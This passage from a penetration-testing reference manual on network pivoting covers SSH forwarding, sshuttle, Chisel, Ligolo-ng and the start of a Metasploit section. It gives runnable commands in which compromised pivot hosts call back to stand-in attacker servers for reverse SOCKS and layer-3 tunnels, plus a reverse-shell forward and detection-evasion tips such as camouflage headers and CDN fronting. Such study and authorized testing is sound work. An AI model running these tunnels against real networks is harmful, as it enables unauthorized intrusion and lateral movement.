---
id: pivoting-guide
title: "Comprehensive Network Pivoting in Adversarial Operations"
sidebar_label: "Network Pivoting"
sidebar_position: 1
description: "Reference guide for network pivoting methodologies, tools, and techniques used in authorized penetration testing and red team post-exploitation operations."
keywords:
  - network pivoting
  - lateral movement
  - penetration testing
  - red teaming
  - post exploitation
  - chisel
  - ligolo-ng
  - sliver
  - havoc c2
  - villain
  - metasploit pivoting
  - sshuttle
  - gost
  - frp
  - wstunnel
  - rathole
  - iodine
  - ptunnel-ng
  - neo-regeorg
  - microsocks
  - proxychains-ng
  - wireguard
  - cloudflared
  - gl0bal01
  - global01
authors: [gl0bal01]
tags: [Pivoting]
---

# Comprehensive Network Pivoting in Adversarial Operations: An Academic Reference Manual

## Abstract

This reference manual analyses network pivoting methodologies, tools, and techniques used in modern adversarial operations. It covers twenty-four pivoting frameworks across multiple platforms, with implementation examples verified against upstream sources as of **November 2026**, operational security considerations, and detection considerations. The manual serves as both a theoretical foundation and a practical implementation guide for cybersecurity researchers and practitioners.

:::warning Authorized Use Only
This document covers post-exploitation pivoting techniques. All methods described assume you are operating within an **authorized engagement** (signed rules of engagement, defined scope). Applying these techniques against systems you do not have explicit written permission to test is illegal. Stop if your ROE does not cover the target segment.
:::

## 1. Introduction

This guide covers the tools and techniques used to traverse segmented networks once an initial foothold is established. Use it when you have a compromised host and need to reach isolated internal segments — not for initial access or pre-authorization reconnaissance.

Network pivoting constitutes the foundational technique for lateral movement within segmented network infrastructures. This methodology enables adversaries to leverage compromised intermediary systems as communication conduits to access otherwise isolated network segments, effectively circumventing perimeter defenses and network isolation policies.

### 1.1 Pivoting Taxonomy

Network pivoting methodologies can be systematically categorized into four primary classes:

1. **Port Forwarding**: Direct TCP/UDP port redirection through compromised hosts
2. **Protocol Tunneling**: Encapsulation of network traffic within alternative communication protocols
3. **Proxy Chain Establishment**: Sequential routing through multiple intermediary proxy systems
4. **Virtual Network Creation**: Implementation of virtual network interfaces for transparent communication (layer-3 access)

### 1.2 Common Pivoting Scenarios

The following diagram illustrates typical network architectures encountered in adversarial operations:

```mermaid
graph TD
    A[Internet] --> B[DMZ Host<br/>Web Server]
    A --> C[VPN Gateway]

    B --> D[Internal Network<br/>192.168.1.0/24]
    C --> D

    D --> E[Workstation<br/>Finance Dept]
    D --> F[Database Server<br/>10.10.10.100]
    D --> G[Domain Controller<br/>Active Directory]

    E --> H[Restricted Network<br/>172.16.0.0/16]
    F --> I[Database Cluster<br/>Backend Systems]
    G --> J[Management Network<br/>192.168.100.0/24]

    H --> K[Critical Server<br/>SCADA/ICS]
    I --> L[Backup Systems<br/>Offline Storage]
    J --> M[Infrastructure<br/>Network Equipment]

    style A fill:#ff9999
    style B fill:#ffcc99
    style C fill:#ffcc99
    style D fill:#99ccff
    style E fill:#99ffcc
    style F fill:#99ffcc
    style G fill:#99ffcc
    style H fill:#ccccff
    style I fill:#ccccff
    style J fill:#ccccff
    style K fill:#ffcccc
    style L fill:#ffcccc
    style M fill:#ffcccc
```

### 1.3 Evaluation Framework

Each pivoting methodology is evaluated across seven critical dimensions:

| Framework | Stealth | Protocols | Platform | Complexity | Transparency | Persistence | Evasion |
|-----------|---------|-----------|----------|------------|--------------|-------------|---------|
| OpenSSH | Medium | TCP | *nix/Win | Low | Medium | High | Medium |
| sshuttle | Medium | TCP | *nix/Win | Low | High | Medium | Medium |
| Chisel | High | TCP/UDP | Cross | Medium | Medium | High | High |
| Ligolo-ng | High | TCP/UDP/ICMP | Cross | Low | High | Medium | High |
| Metasploit | Low | TCP | Cross | Low | Low | Medium | Low |
| Sliver | High | Multi | Cross | Medium | High | High | Very High |
| Havoc (archived) | High | HTTP(S)/SMB | Cross | High | Medium | High | High |
| Villain | High | TCP/HTTP(S) | Cross | Low | Low | High | High |
| Socat | Medium | TCP/UDP | *nix | High | Low | Low | Medium |
| Netsh portproxy | Medium | TCP | Windows | Low | Low | High | Medium |
| Plink | Medium | TCP | Windows | Low | Medium | High | Medium |
| Neo-reGeorg | High | HTTP(S) | Web | Low | Medium | Low | High |
| Stunnel | High | TCP/TLS | Cross | Medium | Medium | High | High |
| iodine | Very High | DNS | Cross | Medium | High | Medium | Very High |
| ptunnel-ng | Very High | ICMP | Cross | Medium | Low | Medium | Very High |
| microsocks | Medium | TCP | Cross | Low | Low | Low | Medium |
| gost | High | Multi | Cross | High | High | High | High |
| frp | High | Multi | Cross | Medium | Medium | High | High |
| rathole | High | TCP/UDP | Cross | Medium | Medium | High | High |
| wstunnel | High | WS/H2/H3 | Cross | Low | High | High | Very High |
| cloudflared | High | HTTP/2, QUIC | Cross | Low | Low | High | Very High |
| Proxychains-ng | Medium | TCP (client) | *nix | Low | Low | Low | Low |
| WireGuard | Medium | UDP | Cross | Medium | High | High | Low |
| rpivot / reGeorg / dnscat2 | High | HTTP/DNS | Cross | High | Low | Low | High |

:::note Note
Evaluation criteria are based on operational field experience, security research publications, and comparative analysis of tool capabilities in controlled environments. Ratings represent relative assessments under typical deployment scenarios and may vary based on specific implementation, configuration, and defensive posture of target networks.
:::

### 1.4 Tool Version Matrix (verified November 2026)

Command-line surfaces change between releases. The examples in this document were validated against the versions below; re-check the upstream README after any upgrade.

| Tool | Verified version | Release date | Status |
|------|------------------|--------------|--------|
| OpenSSH | 10.6p2 | 2026-11-05 | Active |
| Chisel | 1.12.0 | 2026-08-29 | Active |
| Ligolo-ng | 0.9.2 | 2026-09-26 | Active |
| Metasploit Framework | 6.5.13 | 2026-11-26 | Active |
| Sliver | 1.7.9 | 2026-10-25 | Active |
| Havoc | none (source only) | archived 2026-02-20 | **Archived** |
| Villain | 2.2.1 | 2024-11-05 | Low activity (last commit 2025-05) |
| PuTTY / Plink | 0.85 | 2026-08-16 | Active |
| Proxychains-ng | 4.18 | 2026-11-20 | Active |
| sshuttle | 2.0.0 | 2026-09-28 | Active |
| gost | 3.3.3 | 2026-11-02 | Active |
| frp | 0.72.0 | 2026-11-04 | Active |
| wstunnel | 11.1.0 | 2026-10-19 | Active |
| rathole | 0.5.0 (last tag) | 2023-10-01; commits through 2026-08-23 | Active |
| iodine | 0.9.1 | 2026-11-15 | Active |
| ptunnel-ng | 1.43 | 2024-11-27 | Low activity (last code commit 2024-04) |
| microsocks | 1.0.5 | 2025-02-07 | Stable |
| Neo-reGeorg | 5.3.0 | 2026-01-04 | Active |
| cloudflared | 2026.11.2 | 2026-11-23 | Active |
| bore | 0.6.0 | 2025-06-09 | Active |

:::note Tool Version Volatility
Chisel, Ligolo-ng, Sliver, gost, and frp evolve quickly. Verify flag names, agent syntax, and listener options against the current GitHub READMEs before use — the 1.12 Chisel and 0.8+ Ligolo-ng releases both introduced breaking changes documented in this manual.
:::

### 1.5 Tool Selection Decision Framework

The following flowchart provides a systematic approach for selecting appropriate pivoting tools based on operational constraints:

```mermaid
flowchart TD
    A[Start: Pivot Required] --> B{What does the pivot expose?}

    B -->|SSH credentials| C[OpenSSH -D / -L / -R<br/>sshuttle for full subnets]
    B -->|Only a shell| D{Can you drop a binary?}

    D -->|No| E[Windows built-ins: netsh portproxy<br/>plink.exe / ssh.exe<br/>Linux: socat, ssh -R]
    D -->|Yes| F{Egress allowed from the pivot?}

    F -->|HTTPS outbound| G[Ligolo-ng agent<br/>Chisel client]
    F -->|WebSocket via CDN only| H[wstunnel client<br/>Chisel over Cloudflare]
    F -->|DNS only| I[iodine<br/>dnscat2 legacy]
    F -->|ICMP only| J[ptunnel-ng]
    F -->|No outbound at all| K[Bind listeners:<br/>Ligolo-ng agent -bind<br/>Chisel server on the pivot]

    G --> L{Layer-3 access needed?}
    H --> L
    C --> L
    L -->|Yes| M[Ligolo-ng TUN / autoroute<br/>WireGuard]
    L -->|No, SOCKS is enough| N[Chisel R:socks<br/>wstunnel -R socks5<br/>Sliver socks5]

    E --> T[Implementation]
    I --> T
    J --> T
    K --> T
    M --> T
    N --> T

    style A fill:#e1f5fe
    style T fill:#c8e6c9
    style H fill:#fff3e0
    style I fill:#fff3e0
    style J fill:#fff3e0
    style M fill:#f3e5f5
```

:::note
This decision framework presents a simplified selection process focusing on primary pivoting tools. Modern C2 frameworks such as Sliver offer multi-protocol support (mTLS, HTTP(S), DNS, WireGuard, named-pipe and TCP pivots) and can be used across multiple paths in this flowchart. The framework prioritizes tool selection based on immediate operational constraints rather than comprehensive capability assessment.
:::

### 1.6 Reference Topology and Conventions

All examples assume the following roles:

- **Attacker**: operator workstation (`10.10.10.1`) or an internet-reachable VPS (`vps.example.com`)
- **Pivot**: the first compromised host, dual-homed between the attacker-reachable segment and the internal network
- **Target**: a host on an isolated segment reachable only from the pivot

Direction matters. A **forward** tunnel listens on the attacker side and exits at the pivot; a **reverse** tunnel listens on the attacker/VPS side and exits at the pivot only because the pivot connected outward. Tools name these differently (Chisel `R:` prefix, wstunnel `-R`, Sliver `rportfwd`, SSH `-R`), so each section states explicitly where the listener and the exit point live.

## 2. SSH-Based Pivoting Methodologies

:::note
Commands verified against OpenSSH 10.6. Substitute all placeholder values (for example `pivot_host`, `192.168.1.100`) with those specific to your environment. Ensure you have valid credentials and network connectivity between client and target hosts.
:::

SSH represents the most ubiquitous and well-documented pivoting mechanism, leveraging the native capabilities of the OpenSSH implementation for network traffic redirection. Windows 10 (1809 and later) and Windows Server 2019 ship an OpenSSH client as an optional feature, so `ssh.exe` is frequently available without dropping PuTTY.

### 2.1 Local Port Forwarding

Local port forwarding establishes a listening port on the client machine that forwards connections to a destination through the SSH server (MITRE ATT&CK [T1572](https://attack.mitre.org/techniques/T1572/) — Protocol Tunneling):

```bash
# Basic local port forwarding
ssh -L [bind_address:]local_port:destination_host:destination_port user@ssh_server

# Forward local port 8080 to internal web server
ssh -L 8080:192.168.1.100:80 user@pivot_host

# Bind to loopback only (default) — never expose the relay to your own LAN
ssh -L 127.0.0.1:8080:192.168.1.100:80 user@pivot_host

# Forward multiple ports simultaneously
ssh -L 8080:192.168.1.100:80 -L 3389:192.168.1.101:3389 user@pivot_host

# Background execution; fail loudly if the port cannot be bound
ssh -fN -o ExitOnForwardFailure=yes -L 8080:192.168.1.100:80 user@pivot_host

# Listen on a Unix socket instead of a TCP port (leaves no network listener behind)
ssh -fN -L /tmp/pivot_8080.sock:192.168.1.100:80 user@pivot_host
```

:::note Compression caveat
OpenSSH 10.6 disabled the LZ77 dictionary coder in the transport compressor to mitigate a cross-channel plaintext-recovery attack, so `-C` / `Compression yes` is markedly less effective than in earlier releases. Prefer application-level compression over stacking `-C` on every tunnel.
:::

### 2.2 Remote Port Forwarding

Remote port forwarding creates a listening port on the SSH server that forwards connections back to the client:

```bash
# Basic remote port forwarding
ssh -R [bind_address:]remote_port:destination_host:destination_port user@ssh_server

# Forward pivot host port 8080 to local web server
ssh -R 8080:127.0.0.1:80 user@pivot_host

# Expose the forward to other hosts — only works if sshd_config has
# "GatewayPorts clientspecified" (or "yes"); the client cannot force this
ssh -R 0.0.0.0:8080:127.0.0.1:80 user@pivot_host

# Reverse dynamic forward (OpenSSH 7.6+): SOCKS listener on the pivot's loopback,
# traffic exits from your workstation over the SSH session
ssh -R 1080 user@pivot_host

# Reverse shell establishment
ssh -R 4444:127.0.0.1:4444 user@pivot_host
```

### 2.3 Dynamic Port Forwarding (SOCKS Proxy)

Dynamic port forwarding establishes a SOCKS proxy on the client machine:

```bash
# Basic SOCKS5 proxy on port 1080
ssh -D 1080 user@pivot_host

# SOCKS proxy bound to loopback, backgrounded
ssh -fN -o ExitOnForwardFailure=yes -D 127.0.0.1:1080 user@pivot_host

# Consume it directly with curl (hostname resolved by the proxy, not locally)
curl --socks5-hostname 127.0.0.1:1080 http://192.168.1.100/

# Or through proxychains-ng
proxychains4 nmap -n -sT -Pn -p 445,3389 192.168.1.0/24
```

### 2.4 Advanced SSH Configuration

```bash
# ~/.ssh/config — jump host plus persistent pivots
Host jump
    HostName jump.example.com
    User ops
    IdentityFile ~/.ssh/id_ed25519_jump
    ControlMaster auto
    ControlPath ~/.ssh/sockets/%r@%h-%p
    ControlPersist 10m

Host internal
    HostName 192.168.1.100
    ProxyJump jump
    User username
    DynamicForward 1080
    LocalForward 8080 192.168.1.100:80
    ServerAliveInterval 30
    ServerAliveCountMax 3
    ExitOnForwardFailure yes
    # OpenSSH 10.6+: keepalives on forwarding sockets too ("yes" covers only the transport socket)
    TCPKeepAlive all
```

Multiplexing a single TCP connection keeps the pivot quiet (one sshd session instead of dozens) and lets you add or remove forwards without reconnecting:

```bash
SOCK=~/.ssh/sockets/ops@jump.example.com-22
mkdir -p ~/.ssh/sockets

ssh -fN jump                                              # first connection becomes the master
ssh -S "$SOCK" -O check jump
ssh -S "$SOCK" -O forward -L 8080:192.168.1.100:80 jump   # add a forward to the live master
ssh -S "$SOCK" -O cancel -L 8080:192.168.1.100:80 jump    # remove it
ssh -O channels jump                                      # OpenSSH 10.3+: list open channels
ssh -S "$SOCK" -O exit jump                               # tear the master down
```

### 2.5 Jump Hosts, ProxyJump, and Stdio Forwarding

`-J` / `ProxyJump` (OpenSSH 7.3+) chains through one or more jump hosts and is the modern replacement for hand-written `ProxyCommand` chains:

```bash
# One jump host
ssh -J user@jump_host user@internal_host

# Multiple comma-separated hops, left to right
ssh -J user@jump1,user@jump2 user@internal_host

# Equivalent long form
ssh -o ProxyJump=jump user@internal_host

# Building block: stdio forwarding (OpenSSH 5.4+)
ssh -W internal_host:22 user@jump
ssh -o ProxyCommand='ssh -W %h:%p jump' user@internal_host

# scp and rsync honour the same option
scp -o ProxyJump=jump file.txt user@internal_host:/tmp/
rsync -e 'ssh -J jump' file.txt user@internal_host:/tmp/
```

:::note OpenSSH 10.3 note
`-J` and `-oProxyJump=...` values passed on the command line are now validated for user and host name characters to prevent shell injection through `ProxyCommand` or `Match exec`. Values in configuration files are not validated.
:::

### 2.6 SSH Tunneling Through HTTP and SOCKS Proxies

```bash
# OpenBSD netcat: HTTP CONNECT proxy
ssh -o ProxyCommand='nc -X connect -x proxy_host:8080 %h %p' user@target

# OpenBSD netcat: SOCKS5 proxy
ssh -o ProxyCommand='nc -X 5 -x socks_proxy:1080 %h %p' user@target

# Ncat (Nmap project): HTTP CONNECT proxy
ssh -o ProxyCommand='ncat --proxy proxy_host:8080 --proxy-type http %h %p' user@target

# corkscrew
ssh -o ProxyCommand='corkscrew proxy_host 8080 %h %p' user@target

# Windows: connect.exe (or any ProxyCommand-capable helper)
plink.exe -proxycmd "connect.exe -H proxy:8080 %host %port" user@target

# Chisel in stdio mode — SSH over an HTTP/WebSocket tunnel (see section 3)
ssh -o ProxyCommand='chisel client --auth user:pass https://chisel.example.com stdio:%h:%p' user@internal-host

# wstunnel in stdio mode (see section 13)
ssh -o ProxyCommand="wstunnel client --log-lvl=off -L stdio://%h:%p wss://vps.example.com:443" user@internal-host
```

### 2.7 Server-Side Forwarding Controls

Pivoting over SSH fails silently when the pivot's `sshd_config` restricts forwarding. Check these directives on the pivot (they are server-side only; clients cannot override them):

| Directive | Effect |
|-----------|--------|
| `AllowTcpForwarding no` | Disables `-L`, `-R`, and `-D` (default is `yes`) |
| `AllowTcpForwarding local` | Only `-L` and `-D` work |
| `AllowTcpForwarding remote` | Only `-R` works |
| `DisableForwarding yes` | Disables all forwarding including agent, X11, and tunnel |
| `PermitOpen` | Whitelist of `-L` destinations |
| `PermitListen` | Whitelist of `-R` bind addresses |
| `GatewayPorts clientspecified` | Lets `-R 0.0.0.0:port:` bind on all interfaces |
| `PermitTunnel` | TUN/TAP layer-3 forwarding (disabled by default) |

### 2.8 sshuttle: Transparent Proxy over SSH

sshuttle (2.0.0) routes entire subnets through an SSH host without root on the remote side and without configuring per-port forwards. It uploads its own source to the remote Python interpreter and rewrites local packets with a firewall method (`auto`, `nat`, `nft`, `tproxy`, `pf`, or `ipfw`; the Windows client is experimental).

```bash
# Route two internal subnets through the pivot
sshuttle -r user@pivot 10.10.10.0/24 172.16.5.0/24

# Everything, excluding ranges that must stay local
sshuttle -r user@pivot 0/0 -x 192.168.0.0/16 -x 10.0.0.0/8

# Also proxy DNS through the pivot's resolver
sshuttle --dns -r user@pivot 0/0

# Quick VPN replacement for RFC1918 space (from the official docs)
sshuttle --dns -NHr user@pivot 10.0.0.0/8 172.16.0.0/12 192.168.0.0/16

# Route the subnets in the pivot's routing table (--auto-nets) and copy the
# pivot's known hostnames into your local /etc/hosts (--auto-hosts)
sshuttle --auto-nets --auto-hosts -r user@pivot

# Force a specific packet-capture method (nftables on modern distros)
sshuttle --method nft -r user@pivot 10.10.10.0/24

# Reuse an existing jump configuration
sshuttle --ssh-cmd 'ssh -J jump' -r user@pivot 10.10.10.0/24

# Run as a daemon and print a sudoers snippet so operators need no local sudo prompt
sshuttle -D -r user@pivot 10.10.10.0/24
sshuttle --sudoers-no-modify
```

:::note
sshuttle forwards TCP, plus DNS with `--dns`. UDP only works with `--method tproxy` (Linux, root, and the `ip rule`/`ip route` setup from the tproxy docs); ICMP never traverses it. Pair it with Ligolo-ng or WireGuard when you need ICMP or simpler UDP.
:::

## 3. Chisel Framework: HTTP-Tunneled Network Pivoting

:::note
Commands verified against Chisel 1.12.0. Chisel ships as a single Go binary containing both `server` and `client`. Replace server_ip, `username:password`, ports, and interface names to match your environment.
:::

Chisel implements a fast TCP/UDP tunnel transported over HTTP WebSockets, secured by an SSH-like crypto layer, and is optimized for restrictive networks (MITRE ATT&CK [T1572](https://attack.mitre.org/techniques/T1572/) — Protocol Tunneling). Upgrading to 1.12 can need action in four places: SOCKS5 access with an `--authfile` needs an explicit `socks` entry (enforced since 1.11.7), `--fingerprint` must be the full SHA256 form, `--auth` must contain a colon, and `chisel client --max-retry-count` now exits non-zero once its retries run out. (`--key` has been deprecated since 1.9 in favour of `--keygen`/`--keyfile`.)

### 3.1 Server Configuration and Management

The server is normally run on the attacker side; the pivot connects out as a client. The server must opt in explicitly to SOCKS (`--socks5`) and reverse remotes (`--reverse`).

```bash
# Basic server with authentication
chisel server --port 8080 --auth username:password

# Allow clients to request reverse remotes (R:socks, R:port:host:port) — required for pivoting
chisel server --port 8080 --auth username:password --reverse

# Allow clients to use the server's internal SOCKS5 proxy (traffic exits at the server)
chisel server --port 8080 --auth username:password --socks5

# TLS with Let's Encrypt (requires port 443 and a DNS record)
chisel server --port 443 --tls-domain chisel.example.com --auth user:pass

# TLS with your own certificate
chisel server --port 443 --tls-key key.pem --tls-cert cert.pem --auth user:pass

# Mutual TLS: the server verifies client certificates against a CA
chisel server --port 443 --tls-key key.pem --tls-cert cert.pem --tls-ca ca.pem --auth user:pass

# Persistent identity key: --keygen writes it, and a server started with --keyfile
# prints the stable SHA256 fingerprint for clients' --fingerprint
chisel server --keygen /path/to/mykey
chisel server --keyfile /path/to/mykey -p 9312 --socks5 --reverse

# Multi-user server with per-user address ACLs
chisel server --port 8080 --authfile users.json --socks5 --reverse

# Camouflage: normal HTTP requests are reverse-proxied to a decoy site
chisel server --port 80 --auth user:pass --backend http://127.0.0.1:8081

# Bind to a specific interface and raise log verbosity (there is no --log-level flag)
chisel server --host 0.0.0.0 --port 8080 --auth user:pass -v
```

An `--authfile` maps credentials to regular expressions over destination addresses. Patterns are **not anchored** by default — anchor them with `^` and `$`:

```json
{
  "pivot:password": ["^10\\.0\\.0\\.\\d+:443$", "^R:127\\.0\\.0\\.1:1080$"],
  "exituser:password": ["^R:127\\.0\\.0\\.1:1080$"],
  "operator:password": ["^socks$", "^10\\.0\\.0\\.\\d+:\\d+$"]
}
```

The file is reloaded live (including editor renames and ConfigMap swaps). When `--socks5` is combined with an `--authfile`, users need an entry matching the token `socks` (the wildcard `""` also works); a user without one is refused at the handshake with `access to 'socks' denied`.

### 3.2 Client Configuration Methodologies

Remotes take the form `[R:]<local-host>:<local-port>:<remote-host>:<remote-port>/<protocol>`. Without the `R:` prefix the **client** listens and the connection is made **from the server**. With `R:` the **server** listens and traffic exits at the **client** — this is the classic pivot direction when the pivot is the client.

```bash
# Reverse SOCKS: server listens on 127.0.0.1:1080, traffic exits through the pivot
chisel client --auth user:pass server_ip:8080 R:socks
chisel client --auth user:pass server_ip:8080 R:1080:socks

# UDP-capable SOCKS5 (TCP CONNECT + UDP ASSOCIATE on the same port) — needs 1.13.0+ on both peers
# (a prerelease as of November 2026; 1.12.0 rejects R:udpsocks)
chisel client --auth user:pass server_ip:8080 R:udpsocks

# Forward SOCKS: the client (pivot) listens locally; traffic exits at the server.
# Use when the chisel server runs ON the pivot and the attacker connects as a client.
chisel server --socks5 --reverse --auth user:pass        # on the pivot
chisel client --auth user:pass pivot_ip:8080 socks       # on the attacker

# Local port forward defined on the client: the client listens on 3306, the server connects to internal_db:3306
chisel client --auth user:pass server_ip:8080 3306:internal_db:3306

# Reverse port forward: server listens on :8000, exits at the client's 127.0.0.1:80
chisel client --auth user:pass server_ip:8080 R:8000:127.0.0.1:80

# Multiple tunnels over one connection
chisel client --auth user:pass server_ip:8080 3306:db:3306 8888:web:80 1433:sql:1433 R:socks

# UDP tunnel
chisel client --auth user:pass server_ip:8080 R:53:dns_server:53/udp
```

### 3.3 Advanced Chisel Configurations

```bash
# Reach the server through a corporate HTTP CONNECT or SOCKS5 proxy
chisel client --auth user:pass --proxy http://admin:password@corp-proxy:8080 server_ip:8080 R:socks
chisel client --auth user:pass --proxy socks5://admin:password@corp-socks:1080 server_ip:8080 R:socks

# Pin the server's key (44-character SHA256 base64 as printed by the server)
chisel client --fingerprint '<sha256-fingerprint-printed-by-server>' --auth user:pass server_ip:8080 R:socks

# Keepalive and exponential backoff control
chisel client --auth user:pass --keepalive 10s \
    --min-retry-interval 2s --max-retry-interval 30s --max-retry-count 10 \
    server_ip:8080 R:socks

# Header and SNI camouflage
chisel client --auth user:pass --header "User-Agent: Mozilla/5.0" \
    --hostname www.example.com --sni www.example.com https://server_ip:443 R:socks

# Verify the server's TLS certificate against a private CA
chisel client --auth user:pass --tls-ca ca.pem https://chisel.example.com R:socks

# Mutual TLS on the client side
chisel client --auth user:pass --tls-cert client.crt --tls-key client.key https://chisel.example.com R:socks

# Lab only: accept any server certificate (the inner SSH fingerprint still applies)
chisel client --auth user:pass --tls-skip-verify https://server_ip:443 R:socks
```

### 3.4 Operational Notes

- **Cloudflare and other CDNs**: Chisel works through CDNs that support WebSockets. Keep the default `25s` keepalive to stay under CDN idle timeouts; the CDN terminates TLS but cannot read the inner SSH layer, so `--fingerprint` still authenticates the server end to end.
- **Signals**: `SIGUSR2` prints process statistics, `SIGHUP` short-circuits the reconnect timer, `SIGTERM`/`SIGINT` trigger a graceful drain (a second signal forces exit).
- **Tuning**: less common knobs are environment variables with a `CHISEL_` prefix, for example `CHISEL_WS_READ_LIMIT` (pre-auth message cap, default 512 KiB), `CHISEL_DIAL_TIMEOUT` (30s), `CHISEL_UDP_MAX_CONNS` (100).
- **Minimum OS**: release binaries built with current Go require Windows 10 / Server 2016 or later; use v1.8.1 or earlier for Windows 7 targets.

## 4. Ligolo-ng: Transparent Network Tunneling

:::note
Commands verified against Ligolo-ng 0.9.2 (documentation at [docs.ligolo.ng](https://docs.ligolo.ng/)). The agent needs no privileges; the proxy needs the ability to create a TUN interface on the attacker side (Wintun on Windows). The 0.8 release added an API/Web UI, a configuration file, daemon mode, and automatic route management. Older blog posts that pass `-tun` to the proxy (removed in 0.5) are obsolete, and `start`/`stop` survive only as aliases of `tunnel_start`/`tunnel_stop`.
:::

Ligolo-ng implements a userland network stack (gVisor) behind a TUN interface, providing transparent layer-3 access to agent-reachable networks without SOCKS or proxychains. TCP, UDP, and ICMP echo are relayed; raw packets are not, so Nmap SYN scans become connect scans.

### 4.1 Proxy and Agent Startup

```bash
# Proxy side (attacker) — Linux only needs a TUN device, which 0.6+ can create itself
sudo ip tuntap add user "$USER" mode tun ligolo
sudo ip link set ligolo up

# Start the proxy with a self-signed certificate (default listen 0.0.0.0:11601)
./proxy -selfcert

# Avoid the default "ligolo" selfcert CN, which is a trivial IoC
./proxy -selfcert -selfcert-domain cdn.example.com

# Let's Encrypt (needs port 80 reachable) with an optional domain whitelist
./proxy -autocert -allow-domains c2.example.com

# Own certificates
./proxy -certfile certs/cert.pem -keyfile certs/key.pem

# WebSocket listener behind a CDN / reverse proxy (prefix the scheme)
./proxy -laddr https://0.0.0.0:443 -selfcert

# Daemon mode without the CLI, driven through the Web UI / API (default API 127.0.0.1:8080).
# The API only starts with web.enabled: true in ligolo-ng.yaml (default false); otherwise the proxy just warns.
./proxy -selfcert -daemon -api-laddr 127.0.0.1:8080

# Configuration file (see 4.5)
./proxy -selfcert -config ligolo-ng.yaml

# Verbose, no banner
./proxy -selfcert -nobanner -v
```

```bash
# Agent on the pivot — no privileges required
./agent -connect attacker_c2.example.com:11601

# Pin the proxy certificate (print it first with the certificate_fingerprint command)
./agent -connect attacker_c2.example.com:11601 -accept-fingerprint D005527D2683A8F2DB73022FBF23188E064493CFA17D6FCF257E14F4B692E0FC

# Lab only: disable certificate validation
./agent -connect attacker_c2.example.com:11601 -ignore-cert

# Retry the initial connection, then keep reconnecting after a loss (defaults shown)
./agent -connect c2.example.com:11601 -retry -retry-delay 5 -reconnect-delay 20 -reconnect-timeout 300

# Reach the proxy through a SOCKS5 proxy (direct TCP) or an HTTP proxy (WebSocket mode)
./agent -connect c2.example.com:11601 -proxy socks5://user:pass@10.0.0.1:1080
./agent -connect wss://cdn.example.com/proxy -proxy http://user:pass@proxy.corp:8080

# Custom User-Agent for WebSocket mode
./agent -connect wss://cdn.example.com/proxy -ua "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0 Safari/537.36"

# Bind mode: the agent listens instead of calling back and prints its TLS fingerprint
./agent -bind 0.0.0.0:11601
```

### 4.2 Session, Tunnel, and Route Management

All interface and route management can be done from the Ligolo-ng prompt since 0.6; the OS commands are no longer required.

```text
ligolo-ng » session                         # list agents and pick one
? Specify a session : 1 - user@pivot - 10.10.10.50:38000

ligolo-ng » certificate_fingerprint         # print the selfcert fingerprint for -accept-fingerprint
ligolo-ng » interface_create --name evil-cha
ligolo-ng » interface_list                  # aliases: iflist, route_list

[Agent : user@pivot] » ifconfig             # agent interfaces; note the internal subnet
[Agent : user@pivot] » tunnel_start --tun evil-cha
[Agent : user@pivot] » tunnel_list          # aliases: session_list
[Agent : user@pivot] » tunnel_stop --agent 1

ligolo-ng » route_add --name evil-cha --route 192.168.1.0/24
ligolo-ng » route_del --name evil-cha --route 192.168.1.0/24
ligolo-ng » interface_delete --name evil-cha

# One-shot alternative (0.8+): creates the interface, adds the agent's routes, and starts the tunnel
[Agent : user@pivot] » autoroute --with-ipv6

# Connect to a bind-mode agent from the proxy
ligolo-ng » connect_agent --ip pivot_ip:11601 --accept-fingerprint D005527D...

# Terminate a remote agent
[Agent : user@pivot] » kill                 # aliases: agent_kill, session_kill
```

Manual routing, if you prefer the OS tooling:

```bash
sudo ip route add 192.168.1.0/24 dev evil-cha                     # Linux
sudo ifconfig utun4 alias <unused_ip> 255.255.255.0               # macOS: give the utunN device an address first
sudo route add -net 192.168.1.0/24 -interface utun4               # macOS
route add 192.168.1.0 mask 255.255.255.0 0.0.0.0 if <interface_idx>   # Windows (netsh int ipv4 show interfaces)
```

```bash
# Tools run natively against the internal subnet — no proxychains
nmap -n -sV -PE --unprivileged 192.168.1.0/24
```

### 4.3 Listeners on the Agent (Multi-Hop Pivoting)

Ligolo-ng's listeners bind a port **on the agent** and relay connections back to the proxy, which lets a second agent that has no internet access reach the proxy through the first agent.

```text
# Agent 1 (internet-connected pivot) listens on 0.0.0.0:4444 and relays to the proxy's local 11601
[Agent : user@pivot1] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:11601 --tcp
[Agent : user@pivot1] » listener_list
[Agent : user@pivot1] » listener_stop       # interactive selector

# UDP listener example
[Agent : user@pivot1] » listener_add --addr 0.0.0.0:53 --to 10.0.0.53:53 --udp
```

```bash
# Agent 2 (isolated segment) connects to Agent 1 instead of the proxy
./agent -connect 10.24.0.30:4444
# A second session appears on the proxy; run autoroute against it to reach Agent 2's network
```

### 4.4 Web Interface and Multiplayer

The 0.8+ API turns Ligolo-ng into a shared service: multiple operators drive the same proxy through the Web UI or REST API, and agents can be auto-bound to interfaces as they connect.

```yaml
# ligolo-ng.yaml — trimmed example with the Web UI/API on (the generated default has
# web.enabled: false, a "ligolosample" interface, and autobind: false)
web:
  enabled: true
  enableui: true
  listen: 127.0.0.1:8080
  users:
    ligolo: "password"          # rewritten to an argon2id hash on first start
  behindreverseproxy: false
  trustedproxies: ["127.0.0.1"]
  tls:
    enabled: false
    selfcert: false
proxy:
  maxinflight: 4096
  selfcertcache: ligolo-selfcerts
  historyfile: ligolo-ng.history
interface:
  evil-cha:
    routes: ["10.254.0.0/24", "10.255.0.0/24"]
agent:
  deadbeefcafe:                  # agent session identifier
    interface: evil-cha
    autobind: true               # start the tunnel automatically when this agent connects
```

## 5. Metasploit Framework: Pivoting Integration

:::note
Commands verified against Metasploit Framework 6.5.13 and the official [Pivoting in Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html) documentation. Pivoting works over Meterpreter and SSH sessions carried on TCP channels.
:::

Rapid7 now discourages Meterpreter `portfwd` and the legacy `run autoroute` script in favour of the `post/multi/manage/autoroute` module plus the `auxiliary/server/socks_proxy` server. Both legacy forms still function and are shown for completeness.

### 5.1 Session-Based Routing Configuration

```text
# Preferred: the autoroute post module (CMD accepts add, autoadd, print, delete, default)
meterpreter > background
msf > use post/multi/manage/autoroute
msf post(autoroute) > set SESSION 1
msf post(autoroute) > set CMD autoadd          # harvest subnets from the pivot's routing table
msf post(autoroute) > run
msf post(autoroute) > set CMD add              # or add one subnet explicitly (SUBNET/NETMASK only apply to add/delete)
